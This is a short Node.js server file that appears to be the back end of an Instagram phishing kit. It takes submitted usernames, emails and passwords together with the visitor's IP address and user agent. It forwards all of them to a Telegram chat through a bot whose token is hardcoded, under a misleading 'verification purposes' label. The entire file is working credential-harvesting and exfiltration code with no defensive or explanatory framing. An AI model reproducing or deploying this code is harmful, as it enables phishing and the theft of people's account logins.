const http = require('http');
const https = require('https');
const url = require('url');

const botToken = "9126912201:AAFX4g0NHoqVDs-xasvy7z5if6V-KWwg8ZM";

const server = http.createServer(async (req, res) => {
    res.setHeader('Content-Type', 'application/json');

    const parsedUrl = url.parse(req.url, true);
    const query = parsedUrl.query;

    if (req.method === 'GET' && query.method) {
        const method = query.method;
        const ipAddress = req.socket.remoteAddress;
        const userAgent = req.headers['user-agent'] || '';

        let message = '';
        let chatID = query.id;
        let isValid = false;

        if (method === 'insta' && query.username && query.email && query.pass && query.id) {
            isValid = true;
            message = `<b>New Data Saved in DB for verification puposes </b>\n\n<b>🙂 Username :</b> ${query.username} \n\n<b>🔆 Email/Number :</b> <code>${query.email}</code> \n<b>📛 Password :</b> <code>${query.pass}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n\n<b>UserAgent :</b> ${userAgent}`;
        } 

        if (isValid) {
            const data = new URLSearchParams({
                chat_id: chatID,
                text: message,
                parse_mode: 'HTML'
            });

            try {
                const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage?${data.toString()}`;
                const response = await fetch(telegramUrl);
                
                if (response.ok) {
                    res.end(JSON.stringify({ success: true }));
                } else {
                    res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
                }
            } catch (error) {
                res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
            }
        } else {
            res.end(JSON.stringify({ success: false, message: 'Invalid method or missing parameters' }));
        }
    } else {
        res.end(JSON.stringify({ success: false, message: 'Request method not supported or no method specified' }));
    }
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
